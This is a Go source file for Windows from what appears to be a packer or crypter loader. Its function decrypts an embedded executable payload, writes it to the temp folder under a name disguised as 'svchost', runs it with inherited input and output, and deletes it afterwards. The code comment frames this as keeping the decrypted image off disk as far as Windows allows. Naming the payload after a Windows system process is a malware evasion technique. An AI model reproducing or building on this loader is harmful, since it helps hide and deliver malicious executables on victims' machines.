//go:build windows

package main

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"time"
)

// runPayload writes the decrypted PE to a random temp file, runs it with
// inherited stdio and removes the file afterwards. Windows has no anonymous
// executable equivalent to memfd, so the decrypted image touches disk briefly.
func runPayload(payload []byte) error {
	name := fmt.Sprintf("svchost-%d-%d.exe", os.Getpid(), time.Now().UnixNano())
	path := filepath.Join(os.TempDir(), name)
	if err := os.WriteFile(path, payload, 0o700); err != nil {
		return err
	}
	defer os.Remove(path)
	argv := buildPayloadArgv(os.Args[0], os.Args[1:])
	cmd := exec.Command(path, argv[1:]...)
	cmd.Args = argv
	cmd.Env = filterPackEnv(os.Environ())
	cmd.Stdin, cmd.Stdout, cmd.Stderr = os.Stdin, os.Stdout, os.Stderr
	return cmd.Run()
}
